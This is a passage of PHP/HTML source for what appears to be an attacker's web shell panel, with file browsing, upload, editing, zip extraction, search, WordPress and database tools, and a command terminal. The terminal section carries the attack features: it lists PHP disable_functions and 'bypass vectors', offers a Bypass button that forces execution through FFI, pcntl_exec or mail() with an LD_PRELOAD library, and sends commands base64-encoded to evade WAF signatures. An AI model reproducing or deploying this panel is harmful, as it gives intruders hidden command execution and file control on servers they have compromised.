    <div class="card-lbl"><?=$t['disk_used']?></div>
    <div class="card-val"><?=$disk_used?> / <?=$disk_total?>
    <?php if(function_exists('disk_free_space')&&function_exists('disk_total_space')){$pct=round((disk_total_space($current_dir)-disk_free_space($current_dir))/max(1,disk_total_space($current_dir))*100);echo "<div class='disk-bar-wrap'><div class='disk-bar' style='width:{$pct}%'></div></div>";}?>
    </div>
  </div>
  <div class="card"><div class="card-icon ri"><i class="fa-solid fa-clock"></i></div><div class="card-lbl"><?=$t['server_time']?></div><div class="card-val" id="server-clock"><?=date('d M Y H:i:s')?></div></div>
</div>

<!-- NAV BAR -->
<?php $listActive=($view_mode==='list')?'vw-active':'';$gridActive=($view_mode==='grid')?'vw-active':'';?>
<div class="nav-bar">
  <a href="?dir=<?=$eRoot?>&tab=files<?=$lp?>" class="nav-btn home-btn"><i class="fa-solid fa-house-chimney"></i> <?=$t['home']?></a>
  <?php if(!$is_root):?>
  <a href="?dir=<?=$eParent?>&tab=files<?=$lp?>" class="nav-btn"><i class="fa-solid fa-turn-up"></i> <?=$t['up']?></a>
  <?php else:?>
  <span class="nav-btn disabled"><i class="fa-solid fa-turn-up"></i> <?=$t['up']?></span>
  <?php endif;?>
  <span style="flex:1"></span>
  <a href="?dir=<?=$eDir?>&view=list&tab=<?=urlencode($active_tab)?><?=$lp?>" class="nav-btn <?=$listActive?>"><i class="fa-solid fa-list-ul"></i> <?=$t['list_view']?></a>
  <a href="?dir=<?=$eDir?>&view=grid&tab=<?=urlencode($active_tab)?><?=$lp?>" class="nav-btn <?=$gridActive?>"><i class="fa-solid fa-grip"></i> <?=$t['grid_view']?></a>
  <a href="javascript:location.reload()" class="nav-btn"><i class="fa-solid fa-rotate-right"></i> <?=$t['refresh']?></a>
</div>

<!-- BREADCRUMB -->
<div class="bc">
  <a href="?dir=<?=$eRoot?>&tab=files<?=$lp?>" class="bc-home" title="<?=htmlspecialchars((string)$root_dir)?>">
    <i class="fa-solid fa-house-chimney"></i>
  </a>
  <?php
  $last = count($crumbs) - 1;
  foreach ($crumbs as $i => $c):
      $isLast = ($i === $last);
      echo "<span class='bc-sep'><i class='fa-solid fa-chevron-right'></i></span>";
      if ($isLast):
  ?>
      <span class="bc-cur"><i class="fa-solid fa-folder-open"></i><?=htmlspecialchars($c['label'])?></span>
  <?php
      elseif ($c['clickable']):
          $eP = urlencode((string)$c['path']);
  ?>
      <span class="bc-seg-clickable">
          <a href="?dir=<?=$eP?>&tab=files<?=$lp?>" title="<?=htmlspecialchars((string)$c['path'])?>">
              <i class="fa-solid fa-folder" style="color:var(--dim);margin-right:4px;font-size:.7rem"></i><?=htmlspecialchars($c['label'])?>
          </a>
      </span>
  <?php
      else:
  ?>
      <span class="bc-seg-plain" title="<?=htmlspecialchars((string)$c['path'])?>">
          <i class="fa-solid fa-hdd" style="margin-right:4px;font-size:.7rem"></i><?=htmlspecialchars($c['label'])?>
      </span>
  <?php
      endif;
  endforeach;
  ?>
</div>

<!-- TAB BAR -->
<div class="tab-bar">
  <div class="tab <?=$active_tab==='files'?'active':''?>" onclick="switchTab('files')"><i class="fa-solid fa-folder-open"></i> <?=$t['tab_files']?></div>
  <div class="tab <?=$active_tab==='upload'?'active':''?>" onclick="switchTab('upload')"><i class="fa-solid fa-cloud-arrow-up"></i> <?=$t['tab_upload']?></div>
  <div class="tab <?=$active_tab==='create'?'active':''?>" onclick="switchTab('create')"><i class="fa-solid fa-plus"></i> <?=$t['tab_create']?></div>
  <div class="tab <?=$active_tab==='zip'?'active':''?>" onclick="switchTab('zip')"><i class="fa-solid fa-file-zipper"></i> <?=$t['tab_zip']?></div>
  <div class="tab <?=$active_tab==='unzip'?'active':''?>" onclick="switchTab('unzip')"><i class="fa-solid fa-file-import"></i> <?=$t['tab_unzip']?></div>
  <div class="tab <?=$active_tab==='search'?'active':''?>" onclick="switchTab('search')"><i class="fa-solid fa-magnifying-glass"></i> <?=$t['tab_search']?></div>
  <div class="tab <?=$active_tab==='terminal'?'active':''?>" onclick="switchTab('terminal')"><i class="fa-solid fa-terminal"></i> <?=$t['tab_terminal']?></div>
  <div class="tab tab-tools <?=$active_tab==='tools'?'active':''?>" onclick="switchTab('tools')"><i class="fa-solid fa-screwdriver-wrench"></i> <?=$t['tab_tools']?></div>
</div>

<!-- TAB: FILES -->
<div id="tab-files" class="tab-content <?=$active_tab==='files'?'active':''?>">
  <?php if($edit_file):?>
  <div class="editor-banner">
    <i class="fa-solid fa-file-code"></i>
    <span><?=$t['editing']?>: <strong style="color:var(--v3)"><?=htmlspecialchars($edit_file)?></strong></span>
    <a href="?dir=<?=$eDir?>&tab=files<?=$lp?>"><i class="fa-solid fa-xmark"></i> <?=$t['close_editor']?></a>
  </div>
  <div class="panel">
    <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-file-code"></i></div><div class="panel-hdr-title">Editor<span class="panel-hdr-name">— <?=htmlspecialchars($edit_file)?></span></div></div>
    <div class="panel-body">
      <div class="editor-meta">
        <span><i class="fa-solid fa-file"></i> <?=htmlspecialchars($edit_file)?></span>
        <span><i class="fa-solid fa-weight-hanging"></i> <?=$edit_size?></span>
        <span><i class="fa-solid fa-code"></i> <?=strtoupper($edit_ext)?:' — '?></span>
        <span><i class="fa-regular fa-clock"></i> <?=$edit_mtime?></span>
        <span><i class="fa-solid fa-align-left"></i> <?=substr_count($edit_content,"\n")+1?> <?=$t['lines']?></span>
      </div>
      <form method="post" action="?dir=<?=$eDir?>&tab=files<?=$lp?>" id="editorForm" onsubmit="return editorSubmit(this)">
        <input type="hidden" name="file_name" value="<?=htmlspecialchars($edit_file)?>">
        <input type="hidden" name="fc_payload" id="editorPayload">
        <textarea name="file_content" class="field" id="editorArea" onkeydown="editorTab(event)"><?=htmlspecialchars($edit_content)?></textarea>
        <div style="margin-top:10px;display:flex;gap:8px;flex-wrap:wrap;align-items:center">
          <button type="submit" name="save_file" class="btn btn-save"><i class="fa-solid fa-floppy-disk"></i> <?=$t['save']?></button>
          <a href="?dir=<?=$eDir?>&download=<?=urlencode($edit_file)?><?=$lp?>" class="btn btn-c"><i class="fa-solid fa-download"></i> <?=$t['download']?></a>
          <a href="?dir=<?=$eDir?>&tab=files<?=$lp?>" class="btn btn-ghost"><i class="fa-solid fa-xmark"></i> <?=$t['close']?></a>
          <span style="font-size:.68rem;color:var(--mute);margin-left:auto"><i class="fa-solid fa-keyboard"></i> <?=$t['tab_hint']?></span>
        </div>
      </form>
    </div>
  </div>
  <?php endif;?>
  <?php if($rename_file):?>
  <div class="panel">
    <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-pen"></i></div><div class="panel-hdr-title"><?=$t['rename_title']?><span class="panel-hdr-name">— <?=htmlspecialchars($rename_file)?></span></div></div>
    <div class="panel-body">
      <form method="post" action="?dir=<?=$eDir?>&tab=files<?=$lp?>" style="display:flex;gap:9px;flex-wrap:wrap;align-items:center">
        <input type="hidden" name="old_name" value="<?=htmlspecialchars($rename_file)?>">
        <input type="text" name="new_name" placeholder="<?=$t['new_name_ph']?>" class="field-sm" style="flex:1;min-width:180px" required autofocus>
        <button type="submit" name="rename_file" class="btn btn-v"><i class="fa-solid fa-check"></i> <?=$t['rename']?></button>
        <a href="?dir=<?=$eDir?>&tab=files<?=$lp?>" class="btn btn-ghost"><i class="fa-solid fa-xmark"></i> <?=$t['cancel']?></a>
      </form>
    </div>
  </div>
  <?php endif;?>
  <div class="bulk-bar" id="bulkBar">
    <i class="fa-solid fa-layer-group" style="color:var(--v2)"></i>
    <span id="bulkCount">0 <?=$t['bulk_selected']?></span>
    <button class="btn btn-r" onclick="bulkDelete()"><i class="fa-solid fa-trash"></i> <?=$t['bulk_delete']?></button>
    <button class="btn btn-o" onclick="openBulkZipModal()"><i class="fa-solid fa-file-zipper"></i> <?=$t['bulk_zip']?></button>
    <button class="btn btn-ghost" onclick="clearSelection()"><i class="fa-solid fa-xmark"></i> <?=$t['bulk_cancel']?></button>
  </div>
  <div class="tbl-wrap">
    <table>
      <thead>
        <tr>
          <th style="width:34px"><input type="checkbox" id="selectAll" class="row-cb" onclick="toggleSelectAll(this)" title="<?=$t['select_all']?>"></th>
          <th style="width:32%"><?=sort_link('name',$t['name'],'fa-solid fa-file',$sort_by,$current_dir,$sort_dir,$active_tab,$lp)?></th>
          <th style="width:9%"><?=sort_link('size',$t['size'],'fa-solid fa-weight-hanging',$sort_by,$current_dir,$sort_dir,$active_tab,$lp)?></th>
          <th style="width:13%"><?=sort_link('mtime',$t['modified'],'fa-regular fa-clock',$sort_by,$current_dir,$sort_dir,$active_tab,$lp)?></th>
          <th style="width:7%"><?=sort_link('perms',$t['mode'],'fa-solid fa-lock',$sort_by,$current_dir,$sort_dir,$active_tab,$lp)?></th>
          <th class="th-user" style="width:10%"><?=sort_link('user',$t['col_user'],'fa-solid fa-user',$sort_by,$current_dir,$sort_dir,$active_tab,$lp)?></th>
          <th><i class="fa-solid fa-bolt" style="margin-right:4px;color:var(--b3)"></i> <?=$t['action']?></th>
        </tr>
      </thead>
      <tbody><?php listDirectory($current_dir,$sort_by,$sort_dir,$view_mode,$active_tab,$t,$lp);?></tbody>
    </table>
  </div>
</div>

<!-- TAB: UPLOAD -->
<div id="tab-upload" class="tab-content <?=$active_tab==='upload'?'active':''?>">
  <form method="post" enctype="multipart/form-data" action="?dir=<?=$eDir?>&tab=upload<?=$lp?>">
    <div class="panel">
      <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-cloud-arrow-up"></i></div><div class="panel-hdr-title"><?=$t['upload_title']?></div></div>
      <div class="panel-body">
        <div class="file-drop" id="fileDrop">
          <input type="file" name="files[]" id="fileInput" multiple onchange="handleFileChange(this)">
          <div class="file-drop-label"><i class="fa-solid fa-cloud-arrow-up"></i><span id="fileName"><?=$t['upload_hint']?></span></div>
        </div>
        <button type="submit" name="upload" class="btn btn-v"><i class="fa-solid fa-upload"></i> <?=$t['tab_upload']?></button>
        <div style="font-size:.7rem;color:var(--mute)"><i class="fa-solid fa-circle-info" style="color:var(--v2)"></i> <?=$t['upload_to']?>: <code style="color:var(--c2)"><?=htmlspecialchars($current_dir)?></code></div>
      </div>
    </div>
  </form>
</div>

<!-- TAB: CREATE -->
<div id="tab-create" class="tab-content <?=$active_tab==='create'?'active':''?>">
  <div class="panel">
    <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-plus"></i></div><div class="panel-hdr-title"><?=$t['create_title']?></div></div>
    <div class="panel-body">
      <form method="post" action="?dir=<?=$eDir?>&tab=create<?=$lp?>" style="display:flex;gap:9px;flex-wrap:wrap;align-items:center">
        <i class="fa-solid fa-file-circle-plus" style="color:var(--v2)"></i>
        <span style="font-size:.74rem;color:var(--dim);min-width:70px"><?=$t['new_file']?></span>
        <input type="text" name="new_file_name" placeholder="<?=$t['file_ph']?>" class="field-sm" style="flex:1">
        <button type="submit" name="create_file" class="btn btn-c"><i class="fa-solid fa-plus"></i> <?=$t['create_file']?></button>
      </form>
      <hr style="border-color:var(--b1);margin:2px 0">
      <form method="post" action="?dir=<?=$eDir?>&tab=create<?=$lp?>" style="display:flex;gap:9px;flex-wrap:wrap;align-items:center">
        <i class="fa-solid fa-folder-plus" style="color:var(--y)"></i>
        <span style="font-size:.74rem;color:var(--dim);min-width:70px"><?=$t['new_folder']?></span>
        <input type="text" name="new_folder_name" placeholder="<?=$t['folder_ph']?>" class="field-sm" style="flex:1">
        <button type="submit" name="create_folder" class="btn btn-c"><i class="fa-solid fa-plus"></i> <?=$t['create_folder']?></button>
      </form>
    </div>
  </div>
</div>

<!-- TAB: ZIP -->
<div id="tab-zip" class="tab-content <?=$active_tab==='zip'?'active':''?>">
  <div class="panel">
    <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-file-zipper"></i></div><div class="panel-hdr-title"><?=$t['zip_title']?></div></div>
    <div class="panel-body">
      <form method="post" action="?dir=<?=$eDir?>&tab=zip<?=$lp?>">
        <div style="display:flex;gap:9px;align-items:center;flex-wrap:wrap;margin-bottom:11px">
          <input type="text" name="zip_name" placeholder="<?=$t['zip_name_ph']?>" class="field-sm" style="flex:1">
          <button type="submit" name="create_zip" class="btn btn-v"><i class="fa-solid fa-file-zipper"></i> <?=$t['make_zip']?></button>
        </div>
        <div style="font-size:.72rem;color:var(--dim);margin-bottom:7px"><?=$t['select_files']?></div>
        <div style="max-height:260px;overflow-y:auto;background:var(--bg);border:1px solid var(--b2);border-radius:var(--rads);padding:9px;display:flex;flex-direction:column;gap:3px;">
          <?php
          $all_files_zip=array_filter(@scandir($current_dir)?:[], fn($f)=>$f!='.'&&$f!='..'&&is_file($current_dir.'/'.$f));
          if(empty($all_files_zip)) echo '<span style="font-size:.76rem;color:var(--mute)">'.$t['no_files'].'</span>';
          foreach($all_files_zip as $fz):[$ic,$col]=fa_icon($fz);?>
          <label style="display:flex;align-items:center;gap:7px;font-size:.76rem;cursor:pointer;padding:5px 7px;border-radius:var(--radp);transition:background .12s;" onmouseover="this.style.background='var(--s2)'" onmouseout="this.style.background=''">
            <input type="checkbox" name="zip_files[]" value="<?=htmlspecialchars($fz)?>" style="accent-color:var(--v)">
            <i class="<?=$ic?>" style="color:<?=$col?>"></i>
            <span style="flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap"><?=htmlspecialchars($fz)?></span>
            <span style="color:var(--mute);font-family:'Fira Code',monospace;font-size:.67rem"><?=fmt_size(filesize($current_dir.'/'.$fz))?></span>
          </label>
          <?php endforeach;?>
        </div>
      </form>
    </div>
  </div>
</div>

<!-- TAB: UNZIP — UPLOAD ZIP & EKSTRAK LANGSUNG -->
<div id="tab-unzip" class="tab-content <?=$active_tab==='unzip'?'active':''?>">
  <form method="post" enctype="multipart/form-data" action="?dir=<?=$eDir?>&tab=unzip<?=$lp?>">
    <div class="panel">
      <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-file-import"></i></div><div class="panel-hdr-title"><?=$t['unzip_title']?></div></div>
      <div class="panel-body">
        <div class="file-drop" id="zipDrop">
          <input type="file" name="zip_upload" id="zipInput" accept=".zip,application/zip,application/x-zip-compressed" onchange="handleZipChange(this)">
          <div class="file-drop-label"><i class="fa-solid fa-file-zipper"></i><span id="zipName"><?=$t['unzip_hint']?></span></div>
        </div>
        <div class="tool-row">
          <span class="tool-label"><?=$t['unzip_mode']?></span>
          <label class="zip-opt"><input type="radio" name="unzip_mode" value="auto" checked> <?=$t['unzip_mode_auto']?></label>
          <label class="zip-opt"><input type="radio" name="unzip_mode" value="here"> <?=$t['unzip_mode_here']?></label>
        </div>
        <label class="zip-opt"><input type="checkbox" name="unzip_keep" value="1"> <?=$t['unzip_keep']?></label>
        <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center">
          <button type="submit" name="upload_extract_zip" class="btn btn-v"><i class="fa-solid fa-bolt"></i> <?=$t['unzip_btn']?></button>
          <span style="font-size:.72rem;color:var(--mute)"><i class="fa-solid fa-circle-info" style="color:var(--c)"></i> <?=$t['unzip_note']?></span>
        </div>
        <div style="font-size:.72rem;color:var(--mute)"><i class="fa-solid fa-folder"></i> <?=htmlspecialchars($current_dir)?></div>
      </div>
    </div>
  </form>
  <div class="panel">
    <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-box-archive"></i></div><div class="panel-hdr-title"><?=$t['unzip_zip_list']?></div></div>
    <div class="panel-body">
      <?php
      $zips_here = array_values(array_filter(@scandir($current_dir)?:[], fn($f)=>$f!='.'&&$f!='..'&&is_file($current_dir.'/'.$f)&&in_array(strtolower(pathinfo($f,PATHINFO_EXTENSION)),['zip','tar','gz','rar'])));
      if(empty($zips_here)):
      ?>
      <div style="font-size:.78rem;color:var(--mute)"><i class="fa-solid fa-box-open"></i> <?=$t['no_zip_here']?></div>
      <?php else: foreach($zips_here as $zf): [$zi,$zc]=fa_icon($zf); ?>
      <div class="search-result-item" style="cursor:default">
        <i class="<?=$zi?>" style="color:<?=$zc?>"></i>
        <div class="search-result-path"><?=htmlspecialchars($zf)?></div>
        <span style="font-family:'Fira Code',monospace;font-size:.68rem;color:var(--mute)"><?=fmt_size(filesize($current_dir.'/'.$zf))?></span>
        <button type="button" class="btn btn-y" style="padding:5px 12px" onclick="openExtractModal('<?=addslashes($zf)?>')"><i class="fa-solid fa-box-archive"></i> <?=$t['extract_now']?></button>
      </div>
      <?php endforeach; endif;?>
    </div>
  </div>
</div>

<!-- TAB: SEARCH -->
<div id="tab-search" class="tab-content <?=$active_tab==='search'?'active':''?>">
  <form method="post" action="?dir=<?=$eDir?>&tab=search<?=$lp?>">
    <div class="panel">
      <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-magnifying-glass"></i></div><div class="panel-hdr-title"><?=$t['search_title']?></div></div>
      <div class="panel-body">
        <div style="display:flex;gap:9px;flex-wrap:wrap;align-items:center">
          <input type="text" name="search_query" placeholder="<?=$t['search_ph']?>" value="<?=htmlspecialchars($search_query)?>" class="field-sm" style="flex:1">
          <button type="submit" name="search_files" class="btn btn-v"><i class="fa-solid fa-search"></i> <?=$t['search_btn']?></button>
          <?php if($search_query):?><a href="?dir=<?=$eDir?>&tab=search<?=$lp?>" class="btn btn-ghost"><i class="fa-solid fa-xmark"></i> <?=$t['search_reset']?></a><?php endif;?>
        </div>
        <div style="font-size:.7rem;color:var(--mute)"><i class="fa-solid fa-circle-info" style="color:var(--v2)"></i> <?=$t['search_in']?>: <code style="color:var(--c2)"><?=htmlspecialchars($current_dir)?></code></div>
        <?php if($search_query&&!empty($search_results)):?>
        <div style="font-size:.72rem;color:var(--c2)"><i class="fa-solid fa-check-circle"></i> <?=count($search_results)?> <?=$t['results_found']?></div>
        <div style="max-height:380px;overflow-y:auto;display:flex;flex-direction:column;gap:5px;">
          <?php foreach($search_results as $result):?>
          <div class="search-result-item" onclick="location='?dir=<?=urlencode(dirname($result['path']))?>&tab=files<?=$lp?>'">
            <i class="fa-solid <?=$result['is_dir']?'fa-folder':'fa-file'?>" style="color:<?=$result['is_dir']?'#ffd700':'var(--v2)'?>"></i>
            <div class="search-result-path"><?=htmlspecialchars($result['path'])?></div>
            <?php if(!$result['is_dir']&&$result['size']>0):?><span style="font-family:'Fira Code',monospace;font-size:.65rem;color:var(--mute);flex-shrink:0"><?=fmt_size($result['size'])?></span><?php endif;?>
            <div class="search-result-type"><?=$result['is_dir']?'DIR':'FILE'?></div>
          </div>
          <?php endforeach;?>
        </div>
        <?php elseif($search_query):?>
        <div style="font-size:.78rem;color:var(--mute);text-align:center;padding:22px"><i class="fa-solid fa-circle-xmark" style="margin-right:5px;color:var(--r)"></i><?=$t['no_results']?> "<?=htmlspecialchars($search_query)?>"</div>
        <?php endif;?>
      </div>
    </div>
  </form>
</div>

<!-- TAB: TERMINAL -->
<div id="tab-terminal" class="tab-content <?=$active_tab==='terminal'?'active':''?>">
  <div class="panel">
    <div class="panel-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-terminal"></i></div><div class="panel-hdr-title"><?=$t['terminal_title']?></div></div>
    <div class="panel-body">
      <div class="editor-meta">
        <span><i class="fa-solid fa-folder"></i> <?=htmlspecialchars($current_dir)?></span>
        <span><i class="fa-brands fa-php"></i> PHP <?=PHP_VERSION?></span>
        <?php
        $apc_runners = apc_available_runners();
        $apc_dis     = apc_disabled_functions();
        $apc_bp      = apc_bypass_vectors();
        if(empty($apc_runners)) echo '<span style="color:var(--r)"><i class="fa-solid fa-lock"></i> '.$t['shell_disabled'].'</span>';
        else echo '<span style="color:var(--g)"><i class="fa-solid fa-circle-check"></i> runner: '.htmlspecialchars(implode(' → ',$apc_runners)).'</span>';
        echo '<span><i class="fa-solid fa-ban"></i> disable_functions: '.($apc_dis?htmlspecialchars(implode(', ',$apc_dis)):'none').'</span>';
        if($apc_bp) echo '<span style="color:var(--o)"><i class="fa-solid fa-unlock-keyhole"></i> bypass: '.htmlspecialchars(implode(' · ',$apc_bp)).'</span>';
        else echo '<span style="color:var(--mute)"><i class="fa-solid fa-unlock-keyhole"></i> bypass: n/a</span>';
        ?>
      </div>
      <form method="post" action="?dir=<?=$eDir?>&tab=terminal<?=$lp?>" id="termForm" onsubmit="return termSubmit(this)">
        <input type="hidden" name="c_payload" id="cmdPayload">
        <div style="display:flex;gap:9px;align-items:center;flex-wrap:wrap">
          <span style="font-family:'Fira Code',monospace;font-size:.88rem;color:var(--g);flex-shrink:0">$</span>
          <input type="text" name="cmd_input" id="cmdInput" class="field-sm" placeholder="<?=$t['cmd_ph']?>" value="<?=htmlspecialchars($cmd_input_val)?>" autocomplete="off" spellcheck="false" style="flex:1;min-width:200px">
          <button type="submit" name="run_cmd" class="btn btn-v"><i class="fa-solid fa-play"></i> <?=$t['run']?></button>
          <button type="submit" name="run_bypass" class="btn btn-o" title="paksa lewat FFI / pcntl_exec / LD_PRELOAD"><i class="fa-solid fa-unlock-keyhole"></i> Bypass</button>
        </div>
        <div style="display:flex;gap:9px;align-items:center;flex-wrap:wrap;margin-top:7px">
          <span style="font-size:.68rem;color:var(--mute);white-space:nowrap">LD_PRELOAD .so</span>
          <input type="text" name="ld_so" class="field-sm" style="flex:1;max-width:340px" placeholder="/tmp/apc.so — opsional, untuk vektor mail()+LD_PRELOAD" value="<?=htmlspecialchars((string)($cmd_ldso ?? ''))?>">
          <span style="font-size:.66rem;color:var(--mute)">perintah dikirim base64 (anti-signature WAF)</span>
        </div>
      </form>
      <?php if($cmd_output!==''):?>
      <div class="terminal-wrap"><span class="tprompt">$ <?=htmlspecialchars($cmd_input_val)?></span><div class="tout"><?=htmlspecialchars($cmd_output)?></div></div>
      <div class="editor-meta">
        <span><i class="fa-solid fa-gears"></i> runner: <strong style="color:var(--c2)"><?=$cmd_runner!==''?htmlspecialchars($cmd_runner):'—'?></strong></span>
        <span><i class="fa-solid fa-right-left"></i> exit: <strong style="color:var(--c2)"><?=$cmd_code===null?'—':$cmd_code?></strong></span>
        <span><i class="fa-solid fa-sliders"></i> mode: <?=$cmd_mode!==''?htmlspecialchars($cmd_mode):'—'?></span>
        <span><i class="fa-solid fa-list-check"></i> tried: <?=htmlspecialchars($cmd_tried)?></span>
      </div>
      <?php else:?>
      <div style="font-size:.75rem;color:var(--mute);text-align:center;padding:18px;border:1px dashed var(--b2);border-radius:var(--rads)"><i class="fa-solid fa-terminal" style="margin-right:5px;color:var(--b3)"></i><?=$t['output_here']?></div>
      <?php endif;?>
      <div style="font-size:.68rem;color:var(--mute)"><i class="fa-solid fa-triangle-exclamation" style="color:var(--y)"></i> <?=$t['terminal_warn']?></div>
    </div>
  </div>
</div>

<!-- TAB: TOOLS -->
<div id="tab-tools" class="tab-content <?=$active_tab==='tools'?'active':''?>">

  <!-- TOOLS GRID -->
  <div class="tools-grid">
    <div class="tool-card" onclick="toggleToolPanel('tool-sysinfo')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(230,17,44,.15);color:var(--v2)"><i class="fa-solid fa-server"></i></div>
        <div class="tool-card-title"><?=$t['tool_sysinfo']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_sysinfo_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-hash')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,196,46,.12);color:var(--c)"><i class="fa-solid fa-hashtag"></i></div>
        <div class="tool-card-title"><?=$t['tool_hash']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_hash_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-base64')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,215,0,.12);color:var(--y)"><i class="fa-solid fa-code"></i></div>
        <div class="tool-card-title"><?=$t['tool_base64']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_base64_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-chmod')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,159,26,.12);color:var(--o)"><i class="fa-solid fa-lock"></i></div>
        <div class="tool-card-title"><?=$t['tool_chmod']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_chmod_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-json')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,196,46,.12);color:var(--g)"><i class="fa-solid fa-brackets-curly"></i></div>
        <div class="tool-card-title"><?=$t['tool_json']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_json_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-regex')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,106,0,.12);color:var(--pk2)"><i class="fa-solid fa-magnifying-glass-plus"></i></div>
        <div class="tool-card-title"><?=$t['tool_regex']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_regex_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-htpasswd')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,196,46,.12);color:#ffc42e"><i class="fa-solid fa-key"></i></div>
        <div class="tool-card-title"><?=$t['tool_htpasswd']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_htpasswd_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-imgconv')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,61,82,.12);color:#ff8f9c"><i class="fa-solid fa-image"></i></div>
        <div class="tool-card-title"><?=$t['tool_imgcomp']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_imgcomp_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-phpinfo')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,196,46,.12);color:#ffe08a"><i class="fa-brands fa-php"></i></div>
        <div class="tool-card-title"><?=$t['tool_phpinfo']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_phpinfo_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-cron')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,43,58,.12);color:var(--r)"><i class="fa-solid fa-clock-rotate-left"></i></div>
        <div class="tool-card-title"><?=$t['tool_cron']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_cron_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-uuid')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(230,17,44,.14);color:#ff3d52"><i class="fa-solid fa-fingerprint"></i></div>
        <div class="tool-card-title"><?=$t['tool_uuid']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_uuid_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-urlenc')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,106,0,.14);color:#ffa64d"><i class="fa-solid fa-link"></i></div>
        <div class="tool-card-title"><?=$t['tool_urlenc']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_urlenc_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-textstats')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,196,46,.14);color:#ffd700"><i class="fa-solid fa-rectangle-list"></i></div>
        <div class="tool-card-title"><?=$t['tool_textstats']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_textstats_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-passgen')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,43,58,.14);color:#ff2b3a"><i class="fa-solid fa-shield-halved"></i></div>
        <div class="tool-card-title"><?=$t['tool_passgen']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_passgen_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-timestamp')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(255,196,46,.14);color:#ffd700"><i class="fa-solid fa-calendar-days"></i></div>
        <div class="tool-card-title"><?=$t['tool_timestamp']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_timestamp_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-wpadmin')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(35,120,200,.16);color:#6ab0f3"><i class="fa-brands fa-wordpress"></i></div>
        <div class="tool-card-title"><?=$t['tool_wpadmin']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_wpadmin_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-adminer')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(120,200,140,.14);color:#7fd6a0"><i class="fa-solid fa-table-columns"></i></div>
        <div class="tool-card-title"><?=$t['tool_adminer']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_adminer_desc']?></div>
    </div>
    <div class="tool-card" onclick="toggleToolPanel('tool-settings')">
      <div class="tool-card-header">
        <div class="tool-card-icon" style="background:rgba(230,17,44,.14);color:var(--v2)"><i class="fa-solid fa-sliders"></i></div>
        <div class="tool-card-title"><?=$t['tool_settings']?></div>
      </div>
      <div class="tool-card-desc"><?=$t['tool_settings_desc']?></div>
    </div>
  </div>

  <!-- TOOL: SYSTEM INFO -->
  <div id="tool-sysinfo" class="tool-panel">
    <div class="tool-section">
      <div class="tool-section-hdr"><div class="panel-hdr-icon"><i class="fa-solid fa-server"></i></div><span class="panel-hdr-title"><?=$t['tool_sysinfo']?></span></div>
      <div class="tool-section-body">
        <table class="sysinfo-table">
          <?php foreach($sys_info as $k=>$v):?>
